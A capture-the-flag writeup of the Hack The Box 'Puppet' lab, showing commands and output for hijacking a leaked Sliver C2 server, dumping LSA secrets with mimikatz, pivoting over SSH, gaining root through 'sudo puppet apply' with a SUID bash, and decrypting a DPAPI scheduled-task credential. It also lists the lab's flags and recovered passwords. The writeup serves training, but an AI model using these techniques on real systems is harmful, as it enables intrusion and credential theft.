# Puppet — Mini Pro Lab Writeup

**Platform:** Hack The Box / VulnLab (Mini Pro Lab)
**Domain:** `PUPPET` / `puppet.vl`
**Edge IP:** `10.13.38.33`  ·  **Internal subnet:** `172.16.40.0/24`
**Flags:** 4/4 — Sleep · Nightmare · Dance · Puppet Master
**Theme:** Take over an abandoned red-team **Sliver C2** server, pivot through an AD domain, abuse **Puppet** config-management to own the Linux master, and recover the domain `root` account's password from a DPAPI-protected scheduled task.

> This writeup is reconstructed from my own run. Commands are exactly what I executed; each is explained so I can revise the *why*, not just the *what*.

---

## 0. Hosts

| Host | OS | Internal IP | Role |
|------|----|-----------|------|
| PUPPET-PM01 | Linux | 172.16.40.200 (= edge `10.13.38.33`) | Puppet master **+ Sliver C2 server** |
| PUPPET-DC01 | Windows Server | 172.16.40.5 | Domain Controller |
| PUPPET-FILE01 | Windows Server | 172.16.40.50 | File server |

The edge box (`10.13.38.33`) and PM01 (`172.16.40.200`) are the **same machine** — it's dual-homed and runs FTP, SSH, and the Sliver listeners.

---

## 1. Recon — nmap

```bash
nmap -sS -A -oN puppet_scan.txt -vvv 10.13.38.33
```

- `-sS` — SYN (half-open) scan.
- `-A` — OS detection, version detection, default scripts, traceroute.
- `-oN puppet_scan.txt` — save normal output.
- `-vvv` — very verbose.

**Key results:**

| Port | Service | Notes |
|------|---------|-------|
| 21 | vsftpd 3.0.5 | **Anonymous FTP allowed**; hosts `red_127.0.0.1.cfg` + `sliver-client_linux` |
| 22 | OpenSSH 8.9p1 | Standard |
| 8443 | ssl/https-alt | Sliver **HTTPS implant listener** (cert CN=`0.0.0.0`) |
| 31337 | ssl/`Elite` | Sliver **multiplayer/operator listener** — cert `CN=multiplayer`, issuer `CN=operators` |

The combination of `red_*.cfg` (a Sliver **operator config**), the Sliver client binary, and port **31337** (Sliver's default multiplayer port) says the whole box is a **leaked Sliver C2** we're meant to log into as an operator.

---

## 2. Anonymous FTP — grab the operator config

```bash
ftp 10.13.38.33
# Name: anonymous
# Password: anonymous      # NOT blank — vsftpd here rejects an empty anon password
```

> Gotcha: logging in with a blank password returned `530 Login incorrect`. Supplying any non-empty password (`anonymous`) worked. Also, if you hit `Can't bind for data connection: Address already in use`, type `passive` first.

```
ftp> binary                # ensure binary mode (the client is 36 MB)
ftp> ls
ftp> mget *                # pull red_127.0.0.1.cfg + sliver-client_linux
ftp> bye
```

```bash
chmod +x sliver-client_linux
cat red_127.0.0.1.cfg
```

The config is JSON with the operator name (`red`), `lhost`/`lport`, and the mTLS cert material (`ca_certificate`, `certificate`, `private_key`) used to authenticate to the multiplayer listener.

---

## 3. Point the config at the box and import it

The config was generated for a local server (`lhost: 127.0.0.1`). Repoint it at the target:

```bash
sed -i 's/127.0.0.1/10.13.38.33/' red_127.0.0.1.cfg
./sliver-client_linux import red_127.0.0.1.cfg
# -> Saved new client config to: ~/.sliver-client/configs/red_10.13.38.33.cfg
```

- `sed -i 's/old/new/'` — in-place replace `lhost`.
- `import` — registers the operator profile with the local Sliver client.

---

## 4. Troubleshooting: expired operator CA (real detour)

First connect attempt:

```bash
./sliver-client_linux
# Connecting to 10.13.38.33:31337 ...
# Connection to server failed context deadline exceeded
```

Port 31337 was open (`nc -zv 10.13.38.33 31337` → open), so this was a **TLS handshake failure**, not a network problem (Sliver's gRPC retries a failed handshake until timeout and reports it as "deadline exceeded").

Diagnosis — check the certs:

```bash
# CA baked into the operator config
jq -r .ca_certificate red_127.0.0.1.cfg | openssl x509 -noout -subject -issuer -dates
#   subject=CN=operators
#   notAfter=Dec 21 12:24:59 2026 GMT     <-- EXPIRED

# What the server actually presents on 31337
openssl s_client -connect 10.13.38.33:31337 -showcerts </dev/null
#   0 s:CN=multiplayer  i:CN=operators     (leaf valid to 2027)
#   Verify return code: 21 (unable to verify the first certificate)   # just means no CA supplied

# Prove the CA is the problem by supplying it explicitly
jq -r .ca_certificate red_127.0.0.1.cfg > /tmp/operators-ca.pem
openssl s_client -connect 10.13.38.33:31337 -CAfile /tmp/operators-ca.pem </dev/null 2>&1 | grep -i 'verify\|depth'
#   depth=1 CN=operators
#   verify error:num=10:certificate has expired
#   Verify return code: 10 (certificate has expired)
```

**Root cause:** the `operators` CA that signs both the server's `multiplayer` cert *and* is the trust anchor the client uses had **expired**. The Go/gRPC client validates the whole chain (anchor included), so the handshake failed.

This was a lab-side issue (the CA just aged out). I reported it to HTB support with the openssl evidence; they **reissued** the CA. Re-pulling the config over FTP afterward showed the fix:

```bash
jq -r .ca_certificate red_127.0.0.1.cfg | openssl x509 -noout -dates
#   notAfter=Nov 28 06:14:15 2126 GMT     <-- reissued, 100-yr validity
```

> **Workaround if you ever hit an expired-cert handshake and can't wait:** set your clock before the `notAfter` (`sudo timedatectl set-ntp false; sudo date -s '<before expiry>'`) so the chain validates, then restore time afterward. Not needed here once HTB reissued.

---

## 5. Connect — inherit a live C2

```bash
./sliver-client_linux        # select red@10.13.38.33, connects to :31337
sliver > sessions
sliver > beacons
sliver > jobs
```

- `sessions` — interactive implants (live mTLS).
- `beacons` — async check-in implants.
- `jobs` — running listeners.

We inherited a **fully populated C2**: ~24 sessions on **DC01** (several `NT AUTHORITY\SYSTEM`, many `PUPPET\svc_puppet_win_t0`), one `SYSTEM` session on **File01**, beacons as `bruce.smith`/`SYSTEM`, and one `mtls` listener on **8443**. "Puppet" = we're pulling the strings of someone else's implants.

---

## 6. DC01 — read the objective

```bash
sliver > use 278b03ef                 # a DC01 SYSTEM session
sliver (...) > info                    # SYSTEM, Server 2016, Active C2 mtls://172.16.40.200:8443
sliver (...) > ls C:/Users/Administrator/Desktop/
sliver (...) > cat C:/Users/Administrator/Desktop/root.txt
```

- `use <id>` — attach to a session.
- `info` — session details (this revealed `Active C2: 172.16.40.200`, i.e. PM01's internal IP).
- `ls` / `cat` — Sliver's native file ops (use forward slashes to avoid backslash escaping).

`root.txt` is ASCII art + the real goal: **"The final flag is the password of the user `root@puppet.vl`."** Not a flag itself — it tells us the endgame.

---

## 7. File01 — Sleep & Nightmare

```bash
sliver > use ab582dd3                  # File01 SYSTEM session
sliver (...) > pwd                      # test responsiveness (laggy implants)
sliver (...) > ls C:/Users/
sliver (...) > ls C:/Users/bruce.smith/Desktop
sliver (...) > cat C:/Users/bruce.smith/Desktop/flag.txt
#   PUPPET{1c1740d66f707111a911e5f6a96d7d36}      -> Sleep
sliver (...) > cat C:/Users/Administrator/Desktop/flag.txt
#   PUPPET{3b3072985c0759f048842861ef5aac55}      -> Nightmare
```

Because we already have **SYSTEM** on File01 (inherited), both user flags are just file reads — no privesc needed on our part. (In the intended foothold path these map to the `bruce.smith` foothold → PrintNightmare SYSTEM escalation.)

Interesting accounts seen under `C:/Users/`: `svc_inventory_win`, `svc_puppet_win_t0` (and on File01, the Puppet agent runs as `svc_puppet_win_t1`).

---

## 8. Recover `svc_puppet_win_t1` (Puppet's tier-1 runner)

Find the Puppet agent process:

```bash
sliver (...) > ps                       # list processes (note: -e takes a value, so run bare)
#   4036  PUPPET\svc_puppet_win_t1  ruby.exe     <- Puppet agent
```

Token theft via migrate was blocked:

```bash
sliver (...) > migrate --pid 4036        # [!] Access is denied  (process busy/protected on shared box)
```

So I pulled the account's password from the registry instead. The Puppet agent runs as a **service**, so its password is stored as an **LSA secret** — and `lsadump::secrets` reads the SECURITY hive, which **bypasses LSA Protection (PPL)** that had blocked `sekurlsa::logonpasswords` (`acquireLSA 0x5 = access denied`):

```bash
sliver (...) > mimikatz "lsadump::secrets"
#   _SC_puppet / service 'puppet' with username : svc_puppet_win_t1@puppet.vl
#   cur/text: xpNW4dSJ7Qi6oeAa
#   (also DefaultPassword: dLg7+foSGJwgvE  -> autologon, noted)
```

Forge a logon token as that account:

```bash
sliver (...) > make-token -u svc_puppet_win_t1 -d puppet.vl -p xpNW4dSJ7Qi6oeAa
```

- `make-token` — creates a new logon session/token from creds (used for **network** auth), no injection required.

> Note: `mimikatz "<cmd arg>"` splits the quoted string on spaces into separate mimikatz commands, so commands that take flags (e.g. `vault::cred /patch`, `lsadump::dcsync /user:x`) don't pass cleanly through this extension. Use tools that don't need space-flags, or SharpDPAPI (below).

---

## 9. Loot the DC's IT share → SSH key for the Linux master

With the `svc_puppet_win_t1` token, a restricted share on DC01 becomes readable. `execute` spawns a child process that **doesn't** inherit the impersonation token, so use Sliver's **native** `ls`/`cat` (they honor make-token):

```bash
sliver (...) > ls //dc01.puppet.vl/it/
#   .ssh/   Autologon64.exe   firewalls/   PsExec64.exe
sliver (...) > ls //dc01.puppet.vl/it/.ssh/
#   ed25519   ed25519.pub
sliver (...) > ls //dc01.puppet.vl/it/firewalls/
#   config
sliver (...) > cat //dc01.puppet.vl/it/firewalls/config
#   ... username admin secret puppet ...     <- SSH key passphrase = "puppet"
```

Download the key:

```bash
sliver (...) > download //dc01.puppet.vl/it/.ssh/ed25519     /home/mdx/Machines/ProLABS/puppet/ed25519
sliver (...) > download //dc01.puppet.vl/it/.ssh/ed25519.pub /home/mdx/Machines/ProLABS/puppet/ed25519.pub
```

The `ed25519.pub` comment confirms the owner: `svc_puppet_lin_t1@puppet.vl`.

---

## 10. Pivot to PM01 and SSH in

The lab firewall blocks SSH from outside the internal net, so tunnel through a session:

```bash
sliver (...) > portfwd add --bind 2222 -r 172.16.40.200:22
```

- `portfwd add --bind 2222 -r 172.16.40.200:22` — local `127.0.0.1:2222` → PM01's `:22` via the implant.

On Kali:

```bash
cd /home/mdx/Machines/ProLABS/puppet
dos2unix ed25519        # key came off a Windows host — fix CRLF
chmod 600 ed25519       # ssh refuses world-readable keys
ssh -i ed25519 -t 'svc_puppet_lin_t1@puppet.vl'@127.0.0.1 -p 2222
# passphrase: puppet
```

- `-t` — force a TTY.
- The username is the full UPN `svc_puppet_lin_t1@puppet.vl`, then `@127.0.0.1` is the SSH host.

---

## 11. Root on PM01 → **Dance**

```bash
id
#   uid=...(svc_puppet_lin_t1@puppet.vl) groups=...,admins_t1@puppet.vl
sudo -l
#   (ALL) NOPASSWD: /usr/bin/puppet
```

`puppet` runs as root with no password → have it set the SUID bit on bash:

```bash
sudo puppet apply -e 'exec { "suid": command => "chmod u+s /bin/bash", path => "/bin:/usr/bin" }'
/bin/bash -p            # -p keeps the elevated euid
id                      # euid=0(root)
cat /root/flag.txt
#   PUPPET{c093652c9a73eaee0b43e039a04eff77}      -> Dance
```

- `puppet apply -e '<manifest>'` — apply an inline manifest; the `exec` resource runs our command as root.
- `/bin/bash -p` — `-p` prevents bash from dropping the SUID-gained privileges.

---

## 12. Understand the DC01 compromise mechanism

As root on the Puppet master, the manifest that owns DC01 is visible:

```bash
cat /etc/puppet/code/environments/production/manifests/site.pp
#   node 'dc01.puppet.vl' {
#     exec { 'pwn':
#       command => 'C:\Windows\System32\cmd.exe /c \\file01.puppet.vl\files\update.exe',
#     }
#   }
```

This is why DC01 kept spawning SYSTEM sessions: on every puppet run, DC01 executes `update.exe` (the Sliver implant) from File01's share. Root's password is **not** stored here — per the lab it lives in a DPAPI-protected scheduled-task credential on DC01.

---

## 13. DC01 → SYSTEM → **Puppet Master** (final flag)

Back in Sliver. The DC01 SYSTEM sessions had died, so elevate from a live tier-0 session:

```bash
sliver > use 0893dfdf          # a live DC01 svc_puppet_win_t0 session
sliver (...) > getuid           # svc_puppet_win_t0
sliver (...) > getsystem        # spawns a fresh SYSTEM session
sliver > use c6eea21d           # the new SYSTEM session
sliver (...) > getuid           # S-1-5-18  (SYSTEM)
```

- `getsystem` — Sliver escalates from local-admin (tier-0 is admin on the DC) to SYSTEM via a service/named-pipe technique.

Confirm the target credential exists:

```bash
sliver (...) > mimikatz "vault::cred /patch"
#   TargetName : Domain:batch=TaskScheduler:Task:{ACFD7F3B-51A4-4B11-8428-F287E956EC4C}
#   UserName   : PUPPET\root          <- a scheduled task runs as domain root
#   (Credential blank: /patch got split off by the extension's space-tokenizing)
```

Decrypt it with **SharpDPAPI**. First attempt (user triage) failed — the blob is `CRYPTPROTECT_SYSTEM`, so it needs the **machine** masterkeys:

```bash
# on Kali, fetch a precompiled binary
wget https://github.com/Flangvik/SharpCollection/raw/master/NetFramework_4.7_Any/SharpDPAPI.exe

sliver (...) > execute-assembly /home/mdx/Machines/ProLABS/puppet/SharpDPAPI.exe credentials /machine
#   [X] MasterKey GUID not in cache  -> needs machine masterkeys
```

Use `machinetriage`, which (as SYSTEM) pulls the `DPAPI_SYSTEM` LSA secret, derives the machine masterkeys, and decrypts the machine credential + vault stores:

```bash
sliver (...) > execute-assembly /home/mdx/Machines/ProLABS/puppet/SharpDPAPI.exe machinetriage
#   TargetName : Domain:batch=TaskScheduler:Task:{ACFD7F3B-...}
#   UserName   : PUPPET\root
#   Credential : PUPPET{8b6626457fbee7a7e2b74a2aa6754aa9}      -> Puppet Master
```

- `execute-assembly <file> <args>` — runs a .NET assembly in memory on the target; the path is **local** (Kali), the args refer to the **target**.
- `machinetriage` = machine masterkeys + machine credentials + machine vaults in one pass.

The decrypted "password" for `root@puppet.vl` **is** the final flag.

---

## 14. Flag summary

| # | Flag | Location / Method | Value |
|---|------|-------------------|-------|
| 1 | **Sleep** | File01 `bruce.smith` desktop (SYSTEM session read) | `PUPPET{1c1740d66f707111a911e5f6a96d7d36}` |
| 2 | **Nightmare** | File01 `Administrator` desktop (SYSTEM session read) | `PUPPET{3b3072985c0759f048842861ef5aac55}` |
| 3 | **Dance** | PM01 `/root/flag.txt` after `sudo puppet` → root | `PUPPET{c093652c9a73eaee0b43e039a04eff77}` |
| 4 | **Puppet Master** | DC01 SYSTEM → SharpDPAPI `machinetriage` on `PUPPET\root` task cred | `PUPPET{8b6626457fbee7a7e2b74a2aa6754aa9}` |

---

## 15. Cleanup

```bash
sliver (...) > rev2self                 # drop the svc_puppet_win_t1 token
sliver (...) > portfwd rm --id 0        # tear down the PM01 tunnel
# on PM01:
chmod u-s /bin/bash                      # undo the SUID bash
```

---

## 16. Lessons / revision notes

- **Leaked C2 config = full operator access.** Treat a `*.cfg` + client binary on anonymous FTP as game over for that C2.
- **`context deadline exceeded` on a TLS C2** usually means a handshake/cert failure, not just network — check cert dates with openssl; an expired trust-anchor CA breaks the whole chain.
- **LSA Protection (PPL)** blocks `sekurlsa::*` even as SYSTEM → pivot to `lsadump::secrets` (registry-based) for service-account passwords.
- **Service account password → LSA secret** (`_SC_<service>`). Puppet's agent account dropped right out.
- **`make-token` + native Sliver file ops** for impersonated share access (don't use `execute`, its child won't carry the token).
- **Puppet `sudo` = root.** `(ALL) NOPASSWD: /usr/bin/puppet` → `puppet apply -e` arbitrary root exec.
- **Scheduled-task "run as" passwords** live in a DPAPI machine credential → `SharpDPAPI machinetriage` as SYSTEM recovers them in cleartext.
